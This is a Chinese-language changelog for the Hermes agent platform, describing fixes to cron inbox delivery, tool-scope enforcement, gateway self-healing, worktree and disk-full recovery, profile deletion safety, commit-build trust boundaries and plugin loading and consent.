**桌面与网页上建的定时任务有了专门的收件箱**（commit id: c86c9f、0e0504、a6dc2b、ebab83、d6a810、c8fb8f、4a3360、4adacb、5b0855、526ae0、3ce9e2）。从 Desktop/Web 的普通聊天会话创建定时任务，结果此前只是往原聊天里塞一条通知，散在各历史对话里没法统一看，也无法接着定时任务的执行上下文继续聊。新的 `deliver: inbox` 投递目标不建新表、不复制消息：本次执行产生的 cron 会话直接归档进收件箱——在压缩链最新 tip 行的 `model_config` 上打 `cron_inbox` 标记（含任务 id、名字、投递时间与预览），未读状态用会话既有的 `last_read_at` 表达、跨端共享已读状态（`cron/inbox.py:24-125`）。从这类会话创建且未显式指定投递目标时，默认路由就是收件箱；Bot Chat 检测失败按 fail-closed 保留原目标，纯脚本任务禁止收件箱。网关侧的 `inbox.list` 单次查询上限 200 条，走延迟创建的部分索引、自动排除已被压缩的旧根行（`gateway/session_inbox.py:31-179`）；`cron_inbox` 与 `cron_inbox_continued` 进会话模型配置键的继承清单，压缩轮转后标记带到子会话。已结束的收件箱运行可以就地续聊一次：首次续聊同时解析血缘根与活跃 tip，幂等清理 cron 的系统提示词与工具 pin、打上 `cron_inbox_continued` 标记（后续聊天不再把收件箱重新标红），再用 CAS 一次性切换成交互式会话策略；运行中的收件箱保持只读，续聊入口目前只对桌面与网页开放。

**桌面端新建的例行任务默认先暂停**（commit id: 5719c902c8c）。routine（桌面例行页面建的定时任务）的重设计表单此前只能创建已武装的任务——临近到点的日程可能在用户还没看它一眼时就触发。现在新建即以 paused: true 一次请求保存（后端首次锁定写入本来就存暂停态），随后打开例行页由 Resume 武装；Enter 与 Create routine 保持原行为，保存失败草稿留在表单里。保存链随后各自立稳（commit id: c5cf0d66abf、db8048edcab、606798fbdc6）：暂停草稿在 profile store 锁下一次提交；目的地先解析再验证；移除任务之前先废弃它的暂停草稿键，无人引用的草稿不再挂在已删的任务上。

另外 cron 按 profile 隔离：profile `coder` 里的任务存在它自己的目录下、用它自己的密钥和技能执行，共享一份任务表就会把各家的配置和凭据串了味。到点的任务把产出经投递队列送回 Telegram、Discord 等平台，失败有专门的事故记录和重试通道。

**任务的工具范围按任务写的算，不许悄悄扩大**（commit id: 11cebb、7c8810dc21）。任务可以用 `enabled_toolsets` 逐个列出要用的 MCP 服务器——写 toolset 名 `mcp-<server>` 或注册表里的裸名都行——但按任务合并允许清单的辅助函数此前只拿裸名做交集，两种写法对不上，交集永远为空，代码就落到"并集所有已启用服务器"的保底分支：一个只点了文件系统服务器的任务，实际拿到文件系统、GitHub、Slack 全部三家的工具。另一处同源的问题：允许清单只跟"已启用"的服务器比对，配置了但 `enabled: false` 的服务器不在集合里，同样掉进并集——运维为维护临时关掉某个服务器时，无人值守的任务反而被静默扩权到其余所有服务器。两处修复让两种写法等价、且禁用的服务器也计入用户的选择，不再有保底扩权（`hermes_cli/tools_config.py:692`、`:708`）。卫星档案的命名私信主题也找到了正主（commit id: c59b66）：无凭据卫星的 cron 任务经主 profile 的 bot 投递，命名 DM 主题此前记在卫星自己的 config 里——主 bot 找不到那个主题；现在主题持久在 bot owner 的档案下（`gateway/delivery.py:155-170` 的 `_owner_profile` 读取与 HERMES_HOME 覆盖），创建与刷新都在属主的 config.yaml 里进行。

**网关的所有权证明与自愈。** `--replace` 要替换一个已在运行的网关实例，前提是能证明那个 PID 真的属于这个 HERMES_HOME；证明不了就拒绝发信号。此前的实现拒绝后返回失败、进程以退出码 1 结束，配了 `Restart=always` 的 systemd 单元会立刻重启、再次撞上同一个拒绝，WhatsApp 和 cron 就这样在无人值守的主机上无限循环（#135392）。所有权判定只取决于持久化的身份记录，重试改变不了结论，所以出路不是重试：拒绝时把 `gateway_state=startup_failed` 和退出原因**同步**写进 gateway_state.json（带 5 秒上界——此前快照走后台写队列，而硬退出用 `os._exit`，写得慢就死时磁盘上还写着 running，监督进程照着旧记录再来一轮），下一个监督动作据此不再信任旧 PID、直接起一个全新网关。中途试过靠退出码 78（systemd 的 `RestartPreventExitStatus`）把单元永久停住，后来撤了：那会让自愈循环停住，WhatsApp 和 cron 在无人值守的主机上一直躺着——印章本身就是解法，不需要额外惩罚（commit id: 760910、ff9e252d00、8cf3a0b03d）。

`restart --all --detach` 还有自己的一个坑：启动的脱离终端的根网关此前不带 profile 选择器，会跟着 `active_profile` 把某个档案的网关当成根网关启动，现在根 home 固定 `--profile default`（commit id: 9ec17f）。

unit 定义的迁移与覆盖安装也先过一遍可渲染性（commit id: c16375a1b3f、cec50abaf1b、ba4ae812bc8、43c2a1e5b04、b3229d0b2b4）：渲染不出来的 unit 定义不再被装上去；`restart` 采纳 unit 指向的 home 之前先判断重写结果，刷新后的 home 采纳只发生在系统作用域。次级单元的 `User=` 读不出来时迁移拒绝，随后放宽为"只有需要写新的系统级单元时才阻塞"——读不出属主只影响要新写的单元，已在服务的照常运行。

**被删掉的会话 worktree 学会原地重建。** `-w` 参数或桌面端建的会话 worktree 被清掉时（Hermes 自己的退出清理、或文件夹被手删），聊天此前对每条消息都回"工作目录已不存在"，桌面端只剩重试（同样失败）与开新聊天两条路——原地重建的路径只为经典 CLI/TUI 的 resume 存在，桌面端、已挂接的 TUI 与其他查看者都走不到。现在回合路由在准入前先做工作区恢复（`gateway/session_policy.py:1257` 的 `recover_workspace`，进程内 TurnRunner 与受管 worker 都调它）：`<repo>/.worktrees/` 下 Hermes 启动器记录过、或 git 自己仍登记着的缺失树，在原路径、原分支上重建（分支被别处检出时换新分支），查看者收到一条指名新树的警告。路径不变，所以冻结的工作目录与缓存的系统提示词继续有效；Hermes 无从重建的缺失文件夹照旧以 `workspace_unavailable` 拒绝（commit id: 4658fa1eed）。

**无人认领分支的回收按属主判定。** 启动时的无人认领分支清理此前按"没有 worktree 就删"执行，而分支在其工作完成前本来就没有 worktree（引用先于工作树存在）——进行中工作唯一的持久记录被删掉。现在 `_setup_worktree` 在分支 config 里记录创建会话（`hermes_cli/worktree_ops.py:406` 的 `branch.<名>.hermes-session`）：属主已归档才回收，属主存活或无法判定就保留；无属主记录的分支退回年龄门（取分支尖端提交日期与 reflog 修改时间的较大者），无法断代的保留；无论判定如何，本地主干与所有远端都够不着的提交所在分支一律保留（`hermes_cli/worktree_ops.py:1048` 的判定、`:1125` 的回收；commit id: cfd03da7f1、db8f6109e7 等）。

**磁盘满不再是一道谜题。** 满盘时 Hermes 此前起不来，报错还指向模型连接或会话库损坏、每条日志打一份 traceback。现在的处理分四层（commit id: 3fe131678a6 起）：网关在 Hermes 根留一份小文件的真实字节作紧急储备（`runtime.disk_reserve_mb` 默认 16，只在 16 倍于它的空间富余时写入，绝不会自己制造短缺），命令在满盘上启动、会话写入撞上 SQLITE_FULL、例行维护发现满盘时删掉它腾出一步空间；满盘的判定用写探针，剩余空间的数字与 SQLite 的错误文本都不可信；日志文件上的 ENOSPC/EDQUOT 一次性报告并暂停写入，替代逐条 traceback；`hermes worktree prune --emergency` 在每个有 Hermes worktree 的仓库删闲置树的 git 忽略依赖目录（这一步不需要剩余空间），再走常规树回收。储备不会漏进别处：`.disk_reserve` 进了备份与 clone-all 共享的运行时根目录清单——此前每个备份 zip 带 16 MB 随机字节、克隆出的 profile 带一份永不释放的副本（commit id: b5f4792f1d6）；快照文件系统（APFS 本地快照、btrfs、ZFS）或另一条硬链接让删除腾不出空间时，每条释放通告重新问一次磁盘、仍然满就明说（commit id: 50e4b5e6342）。新建 worktree 有空间门（commit id: c757d2f35a7、bd649309113、2d00fc4c8ef、dff4df68c49）：`.worktrees/` 所在盘需要 `worktree_min_free_gb`（默认 2）加两倍检出大小的富余，终端给三选（先跑紧急回收再量、照样创建、取消），非终端打印拒绝并以退出码 1 结束，`--anyway` 显式越过，subagent 回退用父目录，API 以 507 回答直到客户端带 ignoreDiskSpace 重试；门量的是新树实际检出的分支或基点（此前只量 HEAD，带大文件的分支从门下溜过去），量尺寸用 --no-lazy-fetch（blobless 部分克隆里 `git ls-tree -l` 会把缺失 blob 全部下载——实测这个门自己把 50 MB 的 tmpfs 填了 14 MB），低于地板直接拒绝、不量；被删树在 resume 时重建同样过门，腾出空间后桌面端的重试保持可重试（commit id: 60f02fd5d09）。紧急回收自身有两条安全边界：依赖目录里嵌着 git 仓库（可编辑安装的 `.venv/src/<pkg>` 带私有提交）时保留整棵并说明原因（commit id: 29b5d1fd5a3）；`prune --branches-only --emergency` 互相矛盾、直接拒绝，什么也不删（commit id: 86d7e338ef0）。

**重启后的"我回来了"通知有了唯一出处**（commit id: 86a617、1205a010f7、bc8e9107b6、8e5ea80dfb）。网关计划内重启后，下一次启动会向各配置的主频道重放一条"Gateway online"通知，凭据是 `.restart_pending.json` 标记文件——文件名、路径与原子尽力写入收进 `gateway/restart_notice.py` 一处（`restart_notice.py:23`、`:26`、`:30`），全库唯一写入方。要修的正是写入方缺失的情形：Windows 没有 SIGUSR1，`hermes gateway restart` 退化为先 stop 再 start，没人盖章，下次启动读到的只是一次普通停止，通知整个丢掉。盖章时机也有讲究：要在老进程确实消失之后、新进程启动之前——盖早了（stop 之前），还在排空的老进程可能重连、重放通知、顺手删掉标记，新进程反而找不到；start 失败时标记留着，下一次启动仍能补上通知。POSIX 上无服务管理器的保底路径仍按原样不盖章。

话题里出生的定时任务随后可以选每回合开新线程（commit id: 70a76e）。可续的 cron 任务（attach_to_session / cron.mirror_delivery）此前只在来源没有绑定线程时才开新线程——一个守卫让 Telegram 话题里创建的任务把投递送回话题。`platforms.<p>.extra.cron_fresh_thread_per_run: true` 现在让新线程分支对投递到自己会话的任务压过来源话题；显式 `chat_id:thread_id` 指到别的聊天永不压过（commit id: 6e9b02），非布尔值保持来源话题并警告。

定时任务随后给插件开了一个调度口（commit id: 80d6bb 起 6处）：`cron.plugin_api`（`cron/plugin_api.py:1`）让插件调度具名任务并读取投递平台——任务设置的读取按 profile 一个读法（commit id: feceed）、home 的读取与注册失败的报告各有一种说法（commit id: 030a6c）；投递平台的判定用触发那一次的任务设置，`ctx.cron_delivery_platforms` 暴露给插件（commit id: a5a7a0）；`ensure_named_job` 从任务存储读名字（commit id: 5159f3）；触发的投递快照与执行放在一起（commit id: 6a5953）。对话式 /blueprint 保留 blueprint 自己的技能（commit id: 8fc037）。内置晨报对没有配置 Google 的用户不再失败、保持只读（commit id: 7ff4a0、b9b36c9337）。

`hermes plugins config <name>` 让插件设置可以在终端里改（commit id: 631027、65c9b93e0c、595accf662、b1ef9bea69）：列出 `config_schema` 与 `requires_env` 声明的所有设置及当前值，逐项编辑（choices 与 bool 用选择器，数字与 JSON 做类型检查，密钥遮蔽），通过 `save_plugin_settings` 写 `config.yaml`、通过 `PUT /api/env` 写 `.env`，无 TTY 时只打印（`hermes_cli/plugins_settings/cli.py:222`）。环境字段使用平台清单自己的分类（`password`、`secret` 或令牌形状的名字），Discord 一类 `password: true` 的令牌只显示"已设置"、编辑时遮蔽；YAML 解析出非 JSON 值、或解析失败的列表与映射输入被拒绝并给出可读提示。终端安装结束后会列出新插件的声明设置并询问是否现在编辑，默认否，有必填项为空时默认是并列出它们；脚本、`HERMES_NONINTERACTIVE` 与简要安装向导保持只打印一行指引。空白密钥按未设置处理，`has_value` 要求非空值。

目录插件的兼容性有了预警（commit id: d45aac、04f2b88b70、2f1e8f6010、509a92c0aa、f998a982cb）：新增 `scripts/ci/catalog_core_imports/`（31 个分片、约 780 KiB）记录 2,514 个目录插件在其固定 sha 上对 Hermes 的全部导入，解析器复用 `plugin_validate_private_imports.hermes_import_sites`；检查只用 git 对象在 base 与 merge 提交上解析被改模块文件涉及的导入，不联网、不执行插件代码，命中时列出插件、文件行号与导入。`try` 的分支逐个判断：body 与每个 handler 各算一个分支，只有某个分支的 Hermes 导入全部解析成功时插件才算保留该导入；嵌套 try 的回退留在持有它的分支内；模块级 `__getattr__` 只回答它在导入期代码、钩子本身与按名调用的模块函数里拼出的名字。检查从阻塞改为警告：每个插件一条注解、作业摘要与 CI 评审评论各报一次，列出丢失的核心名字、是否私有、是否已在 `plugin_api.json`、受影响的插件与仓库位置。索引是固定 sha 的快照，插件在该点之后新增的导入要等每日重建，检查只判断名字是否存在、不判断行为变化。

被停用的记忆提供方提示也补齐了（commit id: ac1595、d494004173、ac646d1f59）：配置面板遇到 `plugins.disabled` 停用的提供方时返回 `parked_provider_notice`，与命令行、Doctor、agent 一致，不再报"无法加载，请查看日志"；只有被停用的提供方正是当前选中的 `memory.provider` 时才提示"外部记忆已关闭"，命名 profile 的启用命令携带 `-p <profile>`（`plugins/memory/__init__.py:592`）。裸 `hermes` 命令会跟随粘性 `active_profile`，默认主目录的提示在粘性 profile 是别的 profile 时会启用错的主目录，现在仅在没有其他粘性 profile 时才去掉 `-p`，位于 profile 树之外的主目录用 `HERMES_HOME` 加 `-p default` 指明；启用命令始终写明应设置的 `HERMES_HOME`。

**profile 删除的墓碑先于删除写入。** 删除一个命名 profile 时先写墓碑再删目录（`hermes_cli/profiles.py:1699` 的 `delete_profile`）：墓碑从删除开始就是 `incomplete`，目录删净后才改成 `deleted`，Ctrl-C 或进程被杀不会漏记（commit id: 2ce014）；`rmtree` 删掉身份文件后失败、或删到一半被拒，墓碑记录 `incomplete`，同名的创建请求不再把残留当空壳删掉，各入口统一显示"删除未完成"并给出完成删除或改名的命令（commit id: 0ed0cb、b09639b805）；写"完成"时只用 `O_WRONLY|O_TRUNC` 重写、不用 `O_CREAT`，避免把同名新建的 profile 重新墓碑化（commit id: be5f7c）；跨进程创建竞争失败时把 `ENOTEMPTY` 与 `EEXIST` 映射成"已存在"，不再抛原始错误（commit id: 88e01c）。命名 profile 的 home 也永不被隐式创建：七个插件状态写入改用 `mkdir_under_hermes_home`（`hermes_constants.py:494`），会话仍绑在已删除或改名的 profile 上时写入直接抛 `FileNotFoundError`，不再把目录树重新建出来（commit id: 8f2392、72b67603d4）。删除与改名还配了一道进程级的退休守卫：删除时在 `profiles/.deleted/` 落一条区分完成与未完成的墓碑，`hermes_constants.py:505` 经 `os.mkdir` 审计钩子（`_refuse_retired_profile_home`）阻止本进程内任何代码重建一个已记录删除或改名的本 root 下的 profile home；备份恢复经 `restoring_profile_homes` 上下文显式放行；`/api/profiles` 与列表路径跳过墓碑目录并如实报出"删除未完成"，重命名结束后不再向旧名写记录（`hermes_cli/profiles.py:2205` 的 `rename_profile`；commit id: bbf1221567、9491c9e212 等）。

包管理器的租约与锁换了位置（commit id: 8e901a）：generation 内的 `.leases/`、`installs/<key>/.install.lock`、`pm-runtime/.prepare.lock` 移到 `installs/<key>/leases/` 与 `installs/<key>/locks/`，这两条路径跨构建不变，沙箱策略因此可以只给它们写权限（`hermes_cli/runtime_state.py:147` 的 `lease_dirs`）。新旧版本的进程会同时存在，加锁顺序固定为“先旧锁再新锁”，两边总在同一文件上竞争；只读的旧锁只有打不开文件时才跳过，加锁本身失败（如 NFS 的 `ENOLCK`）向上抛出（commit id: b5671d、d86369b9d5）。

配置文件的锁与并发编辑随后各有裁定（commit id: 87ee0daf925、3c2377d3c77、d8829386be3、f4d9a658426、3920da9258c）：等待配置锁的调用方拿到锁之后重查每条 profile 路径——等锁期间路径可能已被别处改写；链接配置（符号链接指向的配置）的驱逐按各自的 home 保留；被替换的配置在驱逐回滚期间保持上锁；符号链接中途被换成另一个文件时，重新取得当前目标的锁；插件更新期间的驱逐保留并发的配置编辑。

依赖世代的废弃接在租约之后（commit id: ba2c357370、ecc30ecc81、c193baba22、ee97a92d8f、3097650307、4c518d864c、ae0773fa83、d0f5bd35ac）。容器部署里进程启动时租约它的依赖世代（一份 1.5-2 GB 的虚拟环境），每次重建发布新世代，但旧世代被进程终身租约，回收器永远删不掉。现在每个进程记录自己持有的世代，`pm/generation_retirement.py:27` 回答"我持有的世代是否已不是当前选择"——更新锁被占用时返回未知（此刻重启可能启动半换状态）。s6 监督的网关槽内 watcher 每 30 秒轮询、连续两次确认过期后，等一个"无任何活跃事务"的时刻：没有已连接客户端、没有进行中的回合、没有后台任务、没有待审批——然后收下准入、以服务重启退出码 75 退出，监督脚本启动新世代；干净退出 0 反而会被当作暂停。阻塞判据 fails closed：任何状态读不到都保持在线。systemd 与 launchd 网关不装这个 watcher（`gateway/dependency_generation_exit.py:43-44` 的轮询与确认数、`:111` 的退出码）。

`hermes update` 替换磁盘文件后，仍在运行的旧版网关可能从已缓存的旧模块导入——新代码用 `importlib.import_module` 加 `getattr` 回退到旧版已有的符号：凭据目录、技能索引描述宽度、技能视图释放等调用点各有一处回退（commit id: 14a763、21ec322b33、c9adedc024）。只有"旧模块缺少新符号"降级，模块缺失或损坏仍抛 `ImportError`；代价是这些调用点不能直接 `from ... import`，可读性变差。

活过更新的进程还有更深的分裂要修（commit id: e55402ef90、ea4f672368、074383f218、2115d74421、2e248ea10d、54bcf3c497、67ee613dc3）。包拆分迁移后，旧进程持有旧包名下的模块对象——带着它们的运行状态：注册在 gate 上的通知器、活跃会话表；更新后新代码 import 当前名字得到第二份拷贝，状态分裂（典型症状：浏览器会话表新代码看不见）。每个被移动包的 `__init__` 开头调用 `rebind_loaded_modules(package)`（`hermes_agent/compat/loaded_modules.py:18`）：按移动表把本进程以旧名加载的模块绑到当前名；当前布局上启动的进程里旧名本就是别名、不重绑，正在加载中的转发文件与包对象不误绑。本区间大量的 `tools/` 拆分迁移（terminal_backends、bots、approval、agent 等）正是这套机制的主要使用者。

**profile 的克隆与并发创建各有一条规矩。** `--clone-from <命名来源>` 克隆命名来源时复制该来源的 `auth.json`，但剥掉单次使用的 OAuth 授权——授权仍留在根存储，因为复制令牌会分叉状态、任一侧刷新都会让另一侧失效；来源是根 profile 时继续共享，来源自己没有 `auth.json` 时按认证回退解析到根 profile（`hermes_cli/profile_provision.py:498` 的 `_logins_home`、`:506` 的 `mirror_launch_credentials`，（commit id: 332d83）、ef6f51f909）。创建回顾里 API 密钥与模型归启动 profile、登录归克隆来源，逐项说明各自来源（commit id: 356939）；登录步骤重新读取克隆来源失败时一份 `auth.json` 都不复制、退回根 profile 并把失败保留为警告（commit id: a26e2a）。`import` 与 `rename` 改为与 `create` 一样在锁下发布：解压到同一文件系统的临时目录、发布是单次 rename，竞争失败者得到常规的"已存在"错误（`hermes_cli/profiles_initialization.py:22` 的 `publish_staging`、`hermes_cli/profiles.py:2150`，（commit id: 427b87））；导入失败时用目标目录旁的隐藏临时目录，清理能删掉解压时重新施加的只读位，Windows 上不再留下半成品（commit id: cbfc05）。

**任意已推送提交可以做一次可下载构建，凭据是带标注的标签。** 标签形如 `commit.<UTC 时间戳>-vX.Y.Z`，与 canary 共用同一套标签识别；版本号写成 `X.Y.Z+commit.<时间戳>`，安装标记与桌面产品身份强制配对——有 commit 标签却没有构建提交号时直接抛错，避免落回稳定身份与它的 `latest` 更新源（commit id: 4e2648，`hermes_cli/update_channel.py:65-67`、`:176`）。打包与交接按标签派生版本，三条发布出口对 commit 标签一律拒绝，Docker 同样关闭（commit id: 825d07）；

新增第三套发布策略：只有 Windows、macOS ARM、Termux 与冒烟测试可以运行，其余全部拒绝，入口命令先写入并推送标注标签、再派发稳定发布工作流（commit id: 716937，`scripts/releases/lanes.py:62-64`、`:123-128`）。理由是不可信提交会在发布机器上执行自己的代码，所以信任边界显式化：标注标签在被信任的默认分支控制器上校验，构建作业只读，录制与暂存搬到独立的控制器作业——提交产出的唯一出口是声明归档里的构建页面，不碰发布、通道、订阅源、Docker 与应用商店（commit id: 0c55aa、dd04421f37）。这批改动带来二十 处连续修补，大多是把"不可信构件的边界"补严：不可信检出关闭凭据持久化、构建腿权限限定到只读；

暂存作业按产物编号下载、要求恰好一个正整数编号；暂存前拒绝目录、符号链接、隐藏条目与非构建包文件，只接受录制器真正读取的那一个包与相邻的块映射文件；解压与录制放进不含存储凭据的步骤；暂存步骤改从控制器检出运行（原先把控制器目录放进模块路径，但解释器优先从工作目录导入，实际仍跑被声明提交的代码）；用显式声明文件取代"读源码文本判断能力"——旧做法在源码里出现标签读取函数就判定支持，而被构建的提交恰好有读取函数、没有打包逻辑，构建因此失败。保留期设为 90 天，默认分支不是 main 时退回无标签构建，分支跑不了控制器时在创建标签之前拒绝。代价是同一件事现在有三份状态需要一致：标签形态、声明消息的精确键集合、被构建树自己声明的打包能力；

每次提交构建还多出四个作业。发布渠道随后分化出 stable 与 canary 两套页面，各自的硬边界有一串修复（commit id: 34e199 起 20 余处）：stable 角色在 channel_releases CLI 里被拒绝、帮助只列 canary（commit id: 537e99、34e19902d0）；stable 键上的页面只被更新的 stable 页面替换，canary 页面写不进去（commit id: f4785e、12849ad777）；stable 的 macOS DMG 别名与下载页在晋级时发布（commit id: 4d4de7），下载面收进一个有类型的所有者（commit id: e2f4d4）；没有 ETag 的 stable DMG 拷贝源被拒绝、拷贝源在任何 feed 移动之前检查（commit id: a906c2、274bc33a78）；feed 晋级由头部更新自己的顺序检查把关（commit id: dbebd8）；copy_object 有一次重试 budget（commit id: 205fdc）；独立的 promote CLI 拒绝 stable 候选（commit id: ff6163）；发布重跑不回填 stable 下载（commit id: c1494b 的文档）。密封分发包（bundle，桌面与网关的密封载荷）两笔：载荷带上 WhatsApp 桥，缺桥的包在密封时失败（commit id: 79c00f）；修订没有的运行时树不再被打进归档（commit id: 1b39ec）。

插件身份与加载边界也收了四轮。仪表盘按插件加载器的方式识别已安装插件，不再只看仪表盘清单里的名字（commit id: edb6cf，`hermes_cli/web_server_dashboard.py:661` 的 `_PluginNameOwners`）：扫描用户、内置与项目三个根目录，读取每个目录"能应答的名字"（目录名、两种清单名），不运行插件代码；名字被另一个已安装插件占用时不注册并记录两个路径，启用只认插件独占的名字、禁用仍然匹配所有声明名。同名判定随后改成安装身份（目录、键、来源）而不是目录叶名（commit id: bb06a6），项目插件不能顶掉用户插件的名字（commit id: 33b195），hosted 插件更新后按清单文件大小与修改时间重扫（commit id: 7f441d）。

**列表不再导入未启用的插件。** 打开插件列表的上下文引擎分类、仪表盘的下拉选项、或任何列出可用调度器的地方，此前都会导入每个提到该接口的用户插件来读可用性——即使它只是被安装、或被禁用列表列出（commit id: 482bf3，`plugins/plugin_loader.py:186` 的 `list_category`）。现在只有被操作者打开的用户插件才被导入，其余仍以插件名与清单描述列出、状态为不可用。配套三处：指名一个被禁用的插件时两条加载路径共用同一拒绝检查并指出重新打开的命令（commit id: 06f5ec）；记忆提供者的列表不再导入被禁用的提供方（commit id: 1d4b20）；选择值指向内置实现时不再被当成选中了同名用户目录（commit id: 56b3d0）。供应商插件有一条更早生效的路径——它在到达通用加载器的拒绝检查之前就交给提供方发现，因此被召回的提供方插件每次查询仍会加载；现在导入前应用同一套离线检查，覆盖两种目录布局与交给插件宿主加载的情形（commit id: d3765e）。缓存文件里存放非 JSON 对象、移除条目的仓库地址是无法解析的 URL，这两类输入也不再中断整条加载链路（commit id: 97c6e9、99e244aed4）。安装时还拒绝把包命名为提供方发现会扫描的保留目录：这样一个清单能把自己的包当提供方加载，而安装、列表、禁用三个界面都显示它未打开（commit id: f1b687）；提供方插件没有启用条目也生效，安装提示因此改成"用禁用关闭"而不是"请启用"（commit id: 376097）。

删除 profile 后的写入边界继续收紧（commit id: 4fc866、31a161a6d2）：绑定到已删除或改名 profile 的网关或插件进程，下一次写入不再用裸递归建目录把 profile 目录重建出来——平台适配器八处（线程计数、评论配对、加密存储、凭据文件锁、认证镜像、次生桥端口记录、入站媒体缓存）与插件宿主解压缓存、Discord 斜杠命令状态、bot 编号缓存、路由目录镜像都改走"命名 home 永不被创建"的边界函数。操作者显式指定的外部路径不走这条边界，避免在提权运行里对该目录做权限修复（commit id: eee77e）。桌面插件还可以自己运行某个 profile 的整个后端（commit id: e7ce85）：插件经 SDK 声明"这个 profile 由我服务"，主进程做原生确认、只接受回环地址、拒绝另一个插件已在服务的或用户连到远程主机的 profile；该 profile 的路由条目写成远端模式，核心把它标记为"在别处运行"时本地网关不再启动，切换与重启表现为一个状态而不是断线；标记目录不可读时按"全部标记"处理，失败关在一侧。三轮评审修正分别处理了切换期间输入框与队列的持有时间、计划性重启时"重发所有被切断请求"造成的重复执行、以及切换失败时只还原自己写的那条路由。插件在别处服务 profile 时，宿主这一侧不再重复运行同一个 profile（commit id: fe9a4b）：插件声明服务的 profile 由插件宿主独占，宿主自己的网关不再把它再起一份。

## 插件、安装与分发

**插件兼容扫描与签名缓存。** Hermes 的插件可能引用旧版本的内部接口（仓库维护一张"已移除接口"清单），启动时要扫描插件源码找出这类引用。一个多路复用网关服务 N 个 profile 就要发现 N 次插件，同一个插件的源码原本要被完整解析 N 遍，启动时间按每 profile 约 0.4 秒线性变差。修法是进程级签名缓存（`hermes_cli/plugin_compat.py`）：给插件目录算一个指纹，即每个 `.py` 文件的（相对路径、修改时间纳秒、大小）三元组；指纹没变就直接用上次的扫描结果，变了才重新解析。注释里算了账：一次文件属性遍历约 1 毫秒，它替代的源码语法分析每个文件约 10 毫秒。用便宜的检查挡住昂贵的重复计算——缓存的关键从来不是"存不存"，而是"怎么安全地判断还新鲜"。

插件的依赖随后学会在启动后到达（commit id: 86a72bb29b3、77cc58b167a 起 4处）。桌面预检可能超时而包管理器还在装——网关启动之后加载一个用户记忆提供方时，它的 SDK 还没进环境，加载就此失败。现在加载任何目录插件前先检查所选环境是否已满足缺失依赖、兼容就交给包管理器采用；检查收进 `plugins/plugin_loader.py` 的 load_plugin_module 一个接入口，记忆、上下文引擎、cron、computer-use 与模型提供方全覆盖（此前只有记忆一条路修了，其余种类要等重启）；检查绝不拒绝加载——畸形的依赖声明只记日志，插件照常可用。采用自身有界：本进程导入过的每个依赖世代都纳入核对，第二次采用改动了启动世代已加载的模块时被拦下，采用彼此串行。桌面侧的依赖同步各有规矩（commit id: 4fa09fae10d、39631153e60、ea3f0cf205f）：同步失败作为欠账报告、只退避自己，默认插件安装照常执行；依赖检查命中签名后跳过插件发现（三个档案的 home 实测约 0.4-0.6 秒降到约 5 毫秒），签名覆盖每个插件的依赖声明、包管理器的记录与所选环境的 pyvenv.cfg，原地改声明骗不过它；恢复之后依赖在网关启动前重新同步。

**延迟导入的两个用途。** 一类为省启动时间：croniter、桌面端插件 SDK 命名空间，都是用到才导入。另一类为测试可控：`env_loader` 原本在文件顶层导入 dotenv（读 `.env` 的流行库），导致测试没法用假模块替换真模块（打桩：用假实现顶替真依赖来控制行为），因为文件一加载真 dotenv 已经进来了；把导入挪到真正用到的函数里，桩才能顶上去。同一个手段，既是性能优化也是依赖可替换的前提。

**插件的越权能力改成显式同意制。** 插件能覆盖内置工具、把 LLM 调用转到别的提供方或模型（花的是用户的钱）、借主 agent 的身份提问与开后台分叉——这些能力此前按散落在配置里的布尔开关控制，安装界面说不出"批准之后插件到底拿到什么"。能力声明与同意机制收拢成一个文件（`hermes_cli/plugin_capabilities.py:30` 的 `CapabilitySpec`）：每个能力 id 一对一映射到强制面上已有的一个信任门，没有强制门的能力 id 刻意不生成、声明了也没用。安装评审把声明的能力清单摆给用户，激活要求显式同意（commit id: fc515d81dc9），落盘的恰好是被批准的能力子集、不多一分（commit id: 9108ff659e4），一个安装决定授予全部声明能力、不再逐项弹问（commit id: 74c2690458e）；subdir 安装的修订解析失败或同意无效时按不可用处理、fail closed（commit id: 2533372ae56）。

**安装器与依赖纪律。** 一条 curl 或 PowerShell 命令装齐 uv、Python 3.11、Node.js、ripgrep、ffmpeg，Windows 上还带一个隔离安装的便携 Git Bash（不碰系统已有的 Git）。依赖管理有一条被事故换来的硬政策：所有依赖必须带版本上界（起因是 litellm 的一次供应链事故和 2026 年 5 月的 Mini Shai-Hulud 蠕虫，恶意版本借着"自动跟新"的宽版本约束扩散），GitHub Actions 引用必须固定到完整 commit SHA，裸 `>=x.y.z` 会被 CI 直接拒绝。更新器的暂存范围也变小了（commit id: 005fbe、001b0eba27、c483933325）：`hermes update` 此前对任何有改动的工作树执行 `git stash push --include-untracked`，检出目录里任何未跟踪的文件夹都会被哈希进 git 对象、从磁盘删掉、恢复时再写回——一个 55 GB 的遗留 worktree 副本（280 万个文件）让这一步跑了好几分钟，拒绝恢复时整个文件夹被留在 stash 里。现在只暂存会冲突的未跟踪条目：更新可能落到的 ref（目标、origin/<branch>、本地 <branch>）在同一路径或其父/子路径上有文件时才暂存，比较前统一大小写折叠，其余用 git 的 exclude 路径规约留在磁盘上（`hermes_cli/update_cmd_stash.py:126-131`、`:266-267`）；更新与桌面端控制之间随后有了原子握手（commit id: d3d6e6045c 等）。一次 `hermes update` 进行中时，dashboard 的取消、强制与提交三个动作此前可能交叉作用——取消想让进程收尾、强制想立刻杀、提交想宣布成功。现在每个动作在一份门文件上原子认领（`<root>/logs/.update-gate-<action_id>`，`hermes_cli/update_cancel_gate.py:3` 起的模块注释）：临时文件先写好，经锁目录（原子 `mkdir`）与 `os.replace` 一次到位地发布，POSIX、Windows NTFS、exFAT 与网络卷行为一致，从不暴露半空的门文件、也从不覆盖已赢家的结论。三种结论互斥：取消只在强制与提交都没赢时成功；强制在任何网关强制 RPC 发出之前先认领——即使 RPC 超时、回调还挂在事件循环上，强制与取消在准入时刻就已经互斥（`hermes_cli/web_routers/update_wait.py:477` 的 `escalate_running_update_force`）；提交只在取消没赢时算数。桌面端据此拿到结构化的端点：判断进行中的更新是在等活跃工作、正在取消、还是可以安全取消，取消认领与并发强制串行化并在认领时就持久化取消记录，别的标签页轮询也能看到。

